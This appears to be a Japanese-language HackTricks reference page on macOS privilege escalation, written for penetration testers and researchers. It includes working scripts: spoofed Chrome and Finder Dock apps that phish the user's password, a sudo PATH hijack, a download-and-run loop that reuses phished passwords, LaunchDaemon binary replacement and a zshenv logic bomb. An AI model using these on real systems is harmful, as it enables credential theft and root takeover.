# <span class="translation-source-anchor" id="macos-privilege-escalation"></span>macOSの権限昇格

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="tcc-privilege-escalation"></span>TCCの権限昇格

TCCの権限昇格をお探しの場合は、こちらをご覧ください：


{{#ref}}
macos-security-protections/macos-tcc/
{{#endref}}

## <span class="translation-source-anchor" id="linux-privesc"></span>Linuxの権限昇格

Linuxやその他のUnix系システムに影響する権限昇格手法の多くは、macOSにも適用できます。こちらをご覧ください：


{{#ref}}
../../linux-hardening/linux-basics/linux-privilege-escalation/README.md
{{#endref}}

## <span class="translation-source-anchor" id="user-interaction"></span>ユーザー操作

### <span class="translation-source-anchor" id="sudo-hijacking"></span>Sudoの乗っ取り

元の[「Sudo Hijacking」手法は、Linuxの権限昇格に関する記事](../../linux-hardening/linux-basics/linux-privilege-escalation/index.html#sudo-hijacking)で確認できます。

ただし、macOSでは**ユーザーの `PATH`** を **`sudo`** の実行時にも**維持します**。つまり、攻撃を実現する別の方法として、被害者が**sudoの実行時に**使う別のバイナリを**乗っ取る**こともできます。

```bash
# Let's hijack ls in /opt/homebrew/bin, as this is usually already in the users PATH
cat > /opt/homebrew/bin/ls <<'EOF'
#!/bin/bash
if [ "$(id -u)" -eq 0 ]; then
    whoami > /tmp/privesc
fi
/bin/ls "$@"
EOF
chmod +x /opt/homebrew/bin/ls

# victim
sudo ls
```

ターミナルを使うユーザーは、ほぼ確実に**Homebrewをインストールしている**ことに注意してください。そのため、**`/opt/homebrew/bin`** 内のバイナリを乗っ取ることも可能です。

### <span class="translation-source-anchor" id="dock-impersonation"></span>Dockでのなりすまし

**ソーシャルエンジニアリング**を利用すれば、Dock内で**たとえばGoogle Chromeになりすまし**、実際には独自のスクリプトを実行できます:

{{#tabs}}
{{#tab name="Chrome Impersonation"}}
いくつか提案します：

- Dock内にChromeがあるか確認し、ある場合はその項目を**削除**し、Dock配列内の同じ位置に**偽の** **Chrome項目を** **追加**します。

<details>
<summary>ChromeのDockなりすましスクリプト</summary>

```bash
#!/bin/sh

# THIS REQUIRES GOOGLE CHROME TO BE INSTALLED (TO COPY THE ICON)
# If you want to removed granted TCC permissions: > delete from access where client LIKE '%Chrome%';

rm -rf /tmp/Google\ Chrome.app/ 2>/dev/null

# Create App structure
mkdir -p /tmp/Google\ Chrome.app/Contents/MacOS
mkdir -p /tmp/Google\ Chrome.app/Contents/Resources

# Payload to execute
cat > /tmp/Google\ Chrome.app/Contents/MacOS/Google\ Chrome.c <<'EOF'
#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>

int main() {
    char *cmd = "open /Applications/Google\\\\ Chrome.app & "
                "sleep 2; "
                "osascript -e 'tell application \"Finder\"' -e 'set homeFolder to path to home folder as string' -e 'set sourceFile to POSIX file \"/Library/Application Support/com.apple.TCC/TCC.db\" as alias' -e 'set targetFolder to POSIX file \"/tmp\" as alias' -e 'duplicate file sourceFile to targetFolder with replacing' -e 'end tell'; "
                "PASSWORD=$(osascript -e 'Tell application \"Finder\"' -e 'Activate' -e 'set userPassword to text returned of (display dialog \"Enter your password to update Google Chrome:\" default answer \"\" with hidden answer buttons {\"OK\"} default button 1 with icon file \"Applications:Google Chrome.app:Contents:Resources:app.icns\")' -e 'end tell' -e 'return userPassword'); "
                "echo $PASSWORD > /tmp/passwd.txt";
    system(cmd);
    return 0;
}
EOF

gcc /tmp/Google\ Chrome.app/Contents/MacOS/Google\ Chrome.c -o /tmp/Google\ Chrome.app/Contents/MacOS/Google\ Chrome
rm -rf /tmp/Google\ Chrome.app/Contents/MacOS/Google\ Chrome.c

chmod +x /tmp/Google\ Chrome.app/Contents/MacOS/Google\ Chrome

# Info.plist
cat << 'EOF' > /tmp/Google\ Chrome.app/Contents/Info.plist
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN"
"http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
    <key>CFBundleExecutable</key>
    <string>Google Chrome</string>
    <key>CFBundleIdentifier</key>
    <string>com.google.Chrome</string>
    <key>CFBundleName</key>
    <string>Google Chrome</string>
    <key>CFBundleVersion</key>
    <string>1.0</string>
    <key>CFBundleShortVersionString</key>
    <string>1.0</string>
    <key>CFBundleInfoDictionaryVersion</key>
    <string>6.0</string>
    <key>CFBundlePackageType</key>
    <string>APPL</string>
    <key>CFBundleIconFile</key>
    <string>app</string>
</dict>
</plist>
EOF

# Copy icon from Google Chrome
cp /Applications/Google\ Chrome.app/Contents/Resources/app.icns /tmp/Google\ Chrome.app/Contents/Resources/app.icns

# Add to Dock
defaults write com.apple.dock persistent-apps -array-add '<dict><key>tile-data</key><dict><key>file-data</key><dict><key>_CFURLString</key><string>/tmp/Google Chrome.app</string><key>_CFURLStringType</key><integer>0</integer></dict></dict></dict>'
sleep 0.1
killall Dock
```

</details>

{{#endtab}}

{{#tab name="Finder Impersonation"}}
いくつか提案します：

- **FinderをDockから削除することはできない**ため、Dockに追加するなら、偽のFinderを本物のすぐ隣に置くとよいでしょう。そのためには、**Dockの配列の先頭に偽のFinder項目を追加する**必要があります。
- 別の方法として、Dockには置かずにそのまま開くこともできます。「FinderがFinderの制御を求めています」という表示は、それほど不自然ではありません。
- ひどいダイアログを表示してパスワードを尋ねることなく**root権限に昇格する**別の方法として、特権操作を実行するためにFinderから実際にパスワードを尋ねさせる方法があります：
  - Finderに、新しい **`sudo`** ファイルを **`/etc/pam.d`** にコピーするよう求めます（パスワード入力のプロンプトには「Finderがsudoをコピーしようとしています」と表示されます）
  - 新しい**Authorization Plugin**をコピーするようFinderに求めます（ファイル名を指定できるため、パスワード入力のプロンプトには「FinderがFinder.bundleをコピーしようとしています」と表示されます）

<details>
<summary>FinderのDockなりすましスクリプト</summary>

```bash
#!/bin/sh

# THIS REQUIRES Finder TO BE INSTALLED (TO COPY THE ICON)
# If you want to removed granted TCC permissions: > delete from access where client LIKE '%finder%';

rm -rf /tmp/Finder.app/ 2>/dev/null

# Create App structure
mkdir -p /tmp/Finder.app/Contents/MacOS
mkdir -p /tmp/Finder.app/Contents/Resources

# Payload to execute
cat > /tmp/Finder.app/Contents/MacOS/Finder.c <<'EOF'
#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>

int main() {
    char *cmd = "open /System/Library/CoreServices/Finder.app & "
                "sleep 2; "
                "osascript -e 'tell application \"Finder\"' -e 'set homeFolder to path to home folder as string' -e 'set sourceFile to POSIX file \"/Library/Application Support/com.apple.TCC/TCC.db\" as alias' -e 'set targetFolder to POSIX file \"/tmp\" as alias' -e 'duplicate file sourceFile to targetFolder with replacing' -e 'end tell'; "
                "PASSWORD=$(osascript -e 'Tell application \"Finder\"' -e 'Activate' -e 'set userPassword to text returned of (display dialog \"Finder needs to update some components. Enter your password:\" default answer \"\" with hidden answer buttons {\"OK\"} default button 1 with icon file \"System:Library:CoreServices:Finder.app:Contents:Resources:Finder.icns\")' -e 'end tell' -e 'return userPassword'); "
                "echo $PASSWORD > /tmp/passwd.txt";
    system(cmd);
    return 0;
}
EOF

gcc /tmp/Finder.app/Contents/MacOS/Finder.c -o /tmp/Finder.app/Contents/MacOS/Finder
rm -rf /tmp/Finder.app/Contents/MacOS/Finder.c

chmod +x /tmp/Finder.app/Contents/MacOS/Finder

# Info.plist
cat << 'EOF' > /tmp/Finder.app/Contents/Info.plist
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN"
"http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
    <key>CFBundleExecutable</key>
    <string>Finder</string>
    <key>CFBundleIdentifier</key>
    <string>com.apple.finder</string>
    <key>CFBundleName</key>
    <string>Finder</string>
    <key>CFBundleVersion</key>
    <string>1.0</string>
    <key>CFBundleShortVersionString</key>
    <string>1.0</string>
    <key>CFBundleInfoDictionaryVersion</key>
    <string>6.0</string>
    <key>CFBundlePackageType</key>
    <string>APPL</string>
    <key>CFBundleIconFile</key>
    <string>app</string>
</dict>
</plist>
EOF

# Copy icon from Finder
cp /System/Library/CoreServices/Finder.app/Contents/Resources/Finder.icns /tmp/Finder.app/Contents/Resources/app.icns

# Add to Dock
defaults write com.apple.dock persistent-apps -array-add '<dict><key>tile-data</key><dict><key>file-data</key><dict><key>_CFURLString</key><string>/tmp/Finder.app</string><key>_CFURLStringType</key><integer>0</integer></dict></dict></dict>'
sleep 0.1
killall Dock
```

</details>

{{#endtab}}
{{#endtabs}}

### <span class="translation-source-anchor" id="password-prompt-phishing--sudo-reuse"></span>パスワード入力プロンプトを使ったフィッシング＋sudoの再利用

マルウェアは、ユーザーの操作を悪用して**sudo を実行できるパスワードを取得**し、プログラムから再利用することがよくあります。一般的な手順は次のとおりです。

1. `whoami`でログイン中のユーザーを特定します。
2. `dscl . -authonly "$user" "$pw"`が成功を返すまで、**パスワード入力を繰り返し求めます**。
3. 認証情報をキャッシュし（例: `/tmp/.pass`）、`sudo -S`（標準入力経由でパスワードを渡す）を使って特権操作を実行します。

最小限の実行例:

```bash
user=$(whoami)
while true; do
  read -s -p "Password: " pw; echo
  dscl . -authonly "$user" "$pw" && break
done
printf '%s\n' "$pw" > /tmp/.pass
curl -o /tmp/update https://example.com/update
printf '%s\n' "$pw" | sudo -S xattr -c /tmp/update && chmod +x /tmp/update && /tmp/update
```

盗んだパスワードは、その後 **`xattr -c`でGatekeeperの隔離属性を解除**したり、LaunchDaemonなどの特権ファイルをコピーしたり、追加のステージを非対話的に実行したりするために再利用できます。<sup>[[1]](#references)</sup>

#### <span class="translation-source-anchor" id="validating-captured-passwords-through-pam"></span>PAMによる取得パスワードの検証

ネイティブアプリのように見えるセキュアなテキスト入力プロンプトでアカウントのパスワード候補を収集し、`dscl`、`security`、`osascript`を起動する代わりに、プロセス内でPAMを通じて検証できます。呼び出し元は`pam_start`でPAMトランザクションを開始し、会話コールバックを通じて候補のパスワードを渡し、`pam_authenticate`を呼び出した後、`pam_end`でトランザクションを終了します。検証に失敗した場合はパスワード入力欄に戻り、成功した場合は別の検証プロセスを起動せずにパスワードを確認できます。PAM認証だけでは、呼び出し元の権限は**昇格せず**、特権操作も許可されません。<sup>[[9]](#references)[[10]](#references)</sup>

ログインパスワードとキーチェーンのパスワードが一致する場合、取得したパスワードは、現在のキーチェーンパスワードを必要とする操作にも使える可能性があります。[キーチェーンのACLとパーティションリストの制約](../macos-red-teaming/macos-keychain.md)を参照してください。<sup>[[10]](#references)</sup>

## <span class="translation-source-anchor" id="newer-macos-specific-vectors-20232026"></span>macOS固有の新しい手法（2023～2026年）

### <span class="translation-source-anchor" id="deprecated-authorizationexecutewithprivileges-still-usable"></span>非推奨の`AuthorizationExecuteWithPrivileges`は今も使用可能

`AuthorizationExecuteWithPrivileges`は10.7で非推奨になりましたが、**Sonoma/Sequoiaでも引き続き動作します**。多くの市販アップデーターは、信頼できないパスを指定して`/usr/libexec/security_authtrampoline`を呼び出します。対象のバイナリがユーザーによる書き込み可能なら、トロイの木馬を仕込み、正規のプロンプトを利用できます。

```bash
# find vulnerable helper calls
log stream --info --predicate 'eventMessage CONTAINS "security_authtrampoline"'

# replace expected helper
cp /tmp/payload /Users/me/Library/Application\ Support/Target/helper
chmod +x /Users/me/Library/Application\ Support/Target/helper
# when the app updates, the root prompt spawns your payload
```

**前述の偽装テクニック**と組み合わせて、信ぴょう性のあるパスワードダイアログを表示します。


### <span class="translation-source-anchor" id="privileged-helper--xpc-triage"></span>特権ヘルパー／XPCのトリアージ

近年のサードパーティ製macOS権限昇格攻撃の多くは、同じパターンに従っています。**root権限のLaunchDaemon**が**Mach/XPCサービス**を **`/Library/PrivilegedHelperTools`** から公開し、その後ヘルパーが**クライアントを検証しない**か、クライアントを**検証するのが遅すぎる**（PID競合）、または**root権限のメソッド**が**ユーザー制御下のパス／スクリプト**を受け取ります。これは、VPNクライアント、ゲームランチャー、アップデーターで最近発見された多くのヘルパーの不具合に共通する脆弱性の種類です。<sup>[[2]](#references)</sup>

迅速なトリアージ用チェックリスト：

```bash
ls -l /Library/PrivilegedHelperTools /Library/LaunchDaemons
plutil -p /Library/LaunchDaemons/*.plist 2>/dev/null | rg 'MachServices|Program|ProgramArguments|Label'
for f in /Library/PrivilegedHelperTools/*; do
  echo "== $f =="
  codesign -dvv --entitlements :- "$f" 2>&1 | rg 'identifier|TeamIdentifier|com.apple'
  strings "$f" | rg 'NSXPC|xpc_connection|AuthorizationCopyRights|authTrampoline|/Applications/.+\.sh'
done
```

特に次のようなヘルパーに注意してください。

- ジョブが`launchd`に読み込まれたままのため、**アンインストール後も**要求を受け付け続ける
- **`/Applications/...`** など、非rootユーザーが書き込み可能なパスからスクリプトを実行したり、設定を読み込んだりする
- **PIDベース**または**バンドルIDのみ**に依存するピア検証は、競合状態を悪用される可能性があります

ヘルパーの認可に関するバグの詳細は、[こちらのページ](macos-proces-abuse/macos-ipc-inter-process-communication/macos-xpc/macos-xpc-authorization.md)をご覧ください。

### <span class="translation-source-anchor" id="filesystem-paths-passed-to-a-root-shell"></span>rootシェルに渡されるファイルシステムパス

特権で動作するファイル監視エージェントは、イベントの`srcFile`または`trgfile`パスをコマンド文字列に整形し、`/bin/bash -c`として`NSTask`で実行すると、通常のファイル作成をコード実行に変えてしまうことがあります。報告されているProofpoint ITM macOSエージェントのバージョン4.4.3.148～5.0.1では、OneDrive Known Folder Move（KFM）が管理対象の`~/Documents`または`~/Desktop`内の変更を報告した際、root権限のFAMサービスがこの処理を行っていました。パスを二重引用符で囲んでも**保護されません**。Bashは二重引用符内でも`$(...)`やバッククォートを評価します。<sup>[[11]](#references)</sup>

許可を得たテストでは、FAMがrootとして実行され、OneDrive KFMの管理対象ディレクトリからイベントを受け取っていることを確認してください。制御対象のファイル名には、作成シェルで実行されないよう、シェル構文をそのまま含める必要があります。ファイル名には`/`を含められないため、パスを含む置換構文を単一のファイル名として使用することはできません。マーカーファイルの所有者から推測するのではなく、サービスの実効ユーザーIDを確認してください。<sup>[[11]](#references)</sup>

**動作しないファイル名プローブ：** 以下の例では、意図したファイルは作成されません。リテラルの置換構文にある`/`はファイル名の一部ではなくパス区切りとして扱われるため、最後の読み取りではroot権限での実行を確認できません。<sup>[[11]](#references)</sup>

```bash
touch "$HOME/Documents/"'$(id > /tmp/fam-root-proof)'
cat /tmp/fam-root-proof
```

同じパスをシェルに渡す誤りは、`.docx`、`.xlsx`、`.pptx`ファイルのMicrosoft Information Protection（MIP）ラベル確認でも発生していました。`OITMIPLabels.initWithFile:`は`/usr/bin/file`用のシェルコマンドを組み立て、一方、`getXMLFromDoc:`は`unzip -p`と`docProps/custom.xml`用のコマンドを組み立てていました。これは**同じインジェクションを引き起こす別のトリガー**であり、別個のエクスプロイト手法ではありません。テスト前に、ラベル処理機能が実際に制御対象のファイルを処理することを確認してください。<sup>[[11]](#references)</sup>

バイナリを調べるには、ARM64 Mach-Oエージェント内の`NSTask setLaunchPath:`の呼び出し箇所を確認し、`/bin/bash`文字列の使用箇所を追跡するとともに、`NSString stringWithFormat:`の引数をファイルシステムイベントまたはドキュメントのパスまでたどってください。`fs_usage`を使って、ファイル作成、FileProviderによる配信、サービスによる処理の関連を確認してください。報告された各メソッドには共通のシェル起動パターンがありました。トレースの基本については[macOSアプリの調査](macos-apps-inspecting-debugging-and-fuzzing/index.html#fs_usage)を参照してください。<sup>[[11]](#references)</sup>

### <span class="translation-source-anchor" id="packagekit-script-environment-inheritance-cve-2024-27822"></span>PackageKitスクリプト環境の継承（CVE-2024-27822）

Appleが**Sonoma 14.5**、**Ventura 13.6.7**、**Monterey 12.7.5**で修正するまで、ユーザーが開始した **`Installer.app`**／**`PackageKit.framework`** 経由のインストールでは、**PKGスクリプトが現在のユーザーの環境内でrootとして実行される**可能性がありました。つまり、**`#!/bin/zsh`** を使用するパッケージは、被害者がインストールすると、攻撃者の **`~/.zshenv`** を読み込み、それを**root**として実行します。<sup>[[3]](#references)</sup>

これは**ロジックボム**として特に興味深いものです。ユーザーアカウントへの足がかりと、書き込み可能なシェル起動ファイルさえあれば、ユーザーが脆弱な**zshベース**のインストーラーを実行するのを待つだけです。これは通常、**MDM/Munki**のデプロイには**当てはまりません**。これらはrootユーザーの環境内で実行されるためです。<sup>[[3]](#references)</sup>

```bash
# inspect a vendor pkg for shell-based install scripts
pkgutil --expand-full Target.pkg /tmp/target-pkg
find /tmp/target-pkg -type f \( -name preinstall -o -name postinstall \) -exec head -n1 {} \;
rg -n '^#!/bin/(zsh|bash)' /tmp/target-pkg

# logic bomb example for vulnerable zsh-based installers
echo 'id > /tmp/pkg-root' >> ~/.zshenv
```

インストーラー固有の悪用について詳しく知りたい場合は、[こちらのページ](macos-files-folders-and-binaries/macos-installers-abuse.md)もご覧ください。

### <span class="translation-source-anchor" id="installer-destination-collision-via-localized"></span>`.localized`を介したインストール先の衝突

一部のサードパーティ製インストーラーは、実行ファイルが`/Applications/Target.app`内の固定パスで指定されたroot権限のLaunchDaemonを登録します。攻撃者が先に**異なるバンドル識別子**でそのバンドルを作成できると、Installerはおとりのバンドルをそのまま残し、本物のアプリを`/Applications/Target.localized/Target.app`に配置する場合があります。デーモンは引き続き元のパスを参照します。そのため、おとりのバンドル内にある攻撃者が制御する実行ファイルは、後でrootとして実行される可能性があります。<sup>[[8]](#references)</sup>

重要な前提条件は次のとおりです。<sup>[[8]](#references)</sup>

1. 攻撃者が想定されるアプリケーションのパスを作成または制御できる。
2. パッケージが競合するバンドルを削除しない。
3. 特権ジョブが、そのバンドル内のハードコードされたパスを使用する。
4. ユーザーまたはMDMのワークフローがパッケージをインストールし、ジョブを登録する。

次のセクションの列挙ループを使って、移動されたバンドルを探し、LaunchDaemonの実行対象を確認してください。<sup>[[8]](#references)</sup>

```bash
find /Applications -type d -name '*.localized' -prune -print
for app in /Applications/*.app; do
  [ -d "$app" ] && stat -f '%Su:%Sg %Sp %N' "$app"
done
```

より安全なインストーラーは、最終的なバンドルの場所を特定し、特権実行ファイルを`/Library/PrivilegedHelperTools`などのroot所有の場所に保持します。また、ジョブを登録または開始する前に、所有権とコード署名を検証する必要があります。<sup>[[8]](#references)</sup>

### <span class="translation-source-anchor" id="writable-launchdaemon-target-hijack"></span>書き込み可能なLaunchDaemon実行対象の乗っ取り

LaunchDaemonのplistがroot所有でも、`Program`または`ProgramArguments`の最初の項目が、ユーザーが書き込み可能なディレクトリを指している場合があります。実行ファイルのモードだけでなく、**パス全体**を確認してください。親ディレクトリが書き込み可能なら、攻撃者はroot所有の実行ファイルの名前を変更し、同じパスに置き換えを作成できる可能性があります。次にジョブが開始されたとき、置き換えたファイルはrootとして実行されます。再起動または通常のサービス再起動だけで実行されます。攻撃者は、システムドメインで`launchctl bootstrap`を実行する権限を必要としません。<sup>[[7]](#references)</sup>

まず、各ターゲットとその直近の親を列挙します。<sup>[[7]](#references)</sup>

```bash
for p in /Library/LaunchDaemons/*.plist; do
  target=$(plutil -extract Program raw -o - "$p" 2>/dev/null)
  [ -n "$target" ] ||
    target=$(plutil -extract ProgramArguments.0 raw -o - "$p" 2>/dev/null)
  [ -n "$target" ] || continue
  printf '\n%s -> %s\n' "$p" "$target"
  ls -ld "$target" "$(dirname "$target")" 2>/dev/null
done
```

ファイルまたはその親ディレクトリが書き込み可能な場合は、元のバイナリを退避し、そのパスを実行可能なペイロードに置き換えます。その後、すでに読み込まれているデーモンが再起動するのを待ちます。<sup>[[7]](#references)</sup>

```bash
target=/path/from/the/plist
mv "$target" "$target.real"
cp /tmp/payload "$target"
chmod 755 "$target"
```

### <span class="translation-source-anchor" id="xnu-smr-credential-pointer-race-cve-2025-24118"></span>XNU SMRの認証情報ポインター競合状態（CVE-2025-24118）

脆弱な`kauth_cred_proc_update`の処理では、SMRリーダーがロックなしでポインターを読み込む一方、非アトミックな`zalloc_ro_mut` APIを使って`proc_ro.p_ucred`を更新していました。公開されているトリガーでは、特別に準備されたsetgidバイナリを使用します。一方のスレッドが実グループIDと実効グループIDを切り替える間、もう一方のスレッドは`getgid()`などのシステムコールを繰り返し実行します。<sup>[[4]](#references)</sup>

```c
// Writer thread inside a setgid binary
while (1) {
    setgid(real_gid);
    setgid(effective_gid);
}
// Reader thread
while (1) observed_gid = getgid();
```

これは完成済みのrootエクスプロイトではなく、**競合状態を引き起こすプリミティブ**として扱ってください。公開されたPoCは、認証情報ポインターの破損を実証しています。多くの場合、カーネルパニックに至ります。研究者が破損を再現できたのはIntelのみで、結果として生じる認証情報オブジェクトを決定論的に制御する方法は示していません。AppleはmacOS 15.3で、更新処理をアトミックなポインター交換に変更しました。<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="sip-bypass-via-migration-assistant-migraine-cve-2023-32369"></span>移行アシスタント経由のSIPバイパス（「Migraine」、CVE-2023-32369）

すでにroot権限を取得していても、SIPによってシステム領域への書き込みは阻止されます。**Migraine**の脆弱性は、移行アシスタントのエンタイトルメント`com.apple.rootless.install.heritable`を悪用して、SIPバイパスを継承する子プロセスを起動し、保護されたパス（例：`/System/Library/LaunchDaemons`）を上書きします。<sup>[[5]](#references)</sup>攻撃の流れ：

1. 稼働中のシステムでroot権限を取得します。
2. 細工した状態を使って`systemmigrationd`を起動し、攻撃者が制御するバイナリを実行させます。
3. 継承したエンタイトルメントを利用してSIPで保護されたファイルにパッチを適用し、再起動後も永続化します。

### <span class="translation-source-anchor" id="nspredicatexpc-expression-smuggling-cve-2023-2353023531-bug-class"></span>NSPredicate/XPC式の持ち込み（CVE-2023-23530/23531の脆弱性クラス）

複数のAppleデーモンは、XPC経由で**NSPredicate**オブジェクトを受け取り、攻撃者が制御可能な`expressionType`フィールドのみを検証しています。任意のセレクターを評価する述語を作成すると、**root権限のXPCサービス内でコードを実行**できます（例：`coreduetd`、`contextstored`）。初期段階のアプリサンドボックス脱出と組み合わせると、**ユーザーへの確認なしに権限を昇格**できます。述語をデシリアライズする一方で、堅牢なvisitorを備えていないXPCエンドポイントを探してください。<sup>[[6]](#references)</sup>

## <span class="translation-source-anchor" id="tcc---root-privilege-escalation"></span>TCC - root権限昇格

### <span class="translation-source-anchor" id="cve-2020-9771---mount_apfs-tcc-bypass-and-privilege-escalation"></span>CVE-2020-9771 - mount_apfsによるTCCバイパスと権限昇格

**すべてのユーザー**（権限のないユーザーも含む）が、`-o noowners`を指定してTime Machineスナップショットを作成・マウントし、そのスナップショット内の**すべてのファイルにアクセス**できます。これにより、ライブボリューム上の所有権チェックを回避できます。必要な権限は、使用するアプリケーション（`Terminal`など）に**フルディスクアクセス**（`kTCCServiceSystemPolicyAllfiles`）が許可されていることだけです。

コマンドと詳しい説明は、TCC回避のページにあります。

{{#ref}}
macos-security-protections/macos-tcc/macos-tcc-bypasses/README.md
{{#endref}}

## <span class="translation-source-anchor" id="sensitive-information"></span>機密情報

これは権限昇格に利用できる可能性があります。


{{#ref}}
macos-files-folders-and-binaries/macos-sensitive-locations.md
{{#endref}}

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="references"></span>参考資料

- [1] [Pentest Partners - 2025年、インフォスティーラーの年](https://www.pentestpartners.com/security-blog/2025-the-year-of-the-infostealer/)
- [2] [CVE-2024-30165：macOS版AWS Client VPNのローカル権限昇格](https://blog.emkay64.com/macos/CVE-2024-30165-finding-and-exploiting-aws-client-vpn-on-macos-for-local-privilege-escalation/)
- [3] [CVE-2024-27822：macOS PackageKitの権限昇格](https://khronokernel.com/macos/2024/06/03/CVE-2024-27822.html)
- [4] [TRAVERTINE：CVE-2025-24118](https://jprx.io/cve-2025-24118/)
- [5] [Microsoft「Migraine」によるSIP回避（CVE-2023-32369）](https://www.microsoft.com/en-us/security/blog/2023/05/30/new-macos-vulnerability-migraine-could-bypass-system-integrity-protection/)
- [6] [Trellix Advanced Research Center - macOSとiOSにおける新たな権限昇格バグのクラス（CVE-2023-23530/23531）](https://www.trellix.com/en-sg/blogs/research/trellix-advanced-research-center-discovers-a-new-privilege-escalation-bug-class-on-macos-and-ios/)
- [7] [LaunchDaemonの乗っ取り：フォルダー権限の不備を利用した権限昇格と永続化](https://bradleyjkemp.dev/post/launchdaemon-hijacking/)
- [8] [.localizedディレクトリを介したmacOSのLPE](https://theevilbit.github.io/posts/localized/)
- [9] [Jamf Threat Labs - PamStealer：クリップボード管理アプリを装うmacOSマルウェア](https://www.jamf.com/blog/pamstealer-macos-infostealer-applescript-rust/)
- [10] [Kaspersky Securelist - 顕微鏡下のMacSync](https://securelist.com/macsync-new-version/121383/)
- [11] [Bishop Fox - Proofpoint ITM macOSのFAM経由のrootコマンドインジェクション](https://bishopfox.com/blog/proofpoint-itm-4-4-3-148-5-0-1)
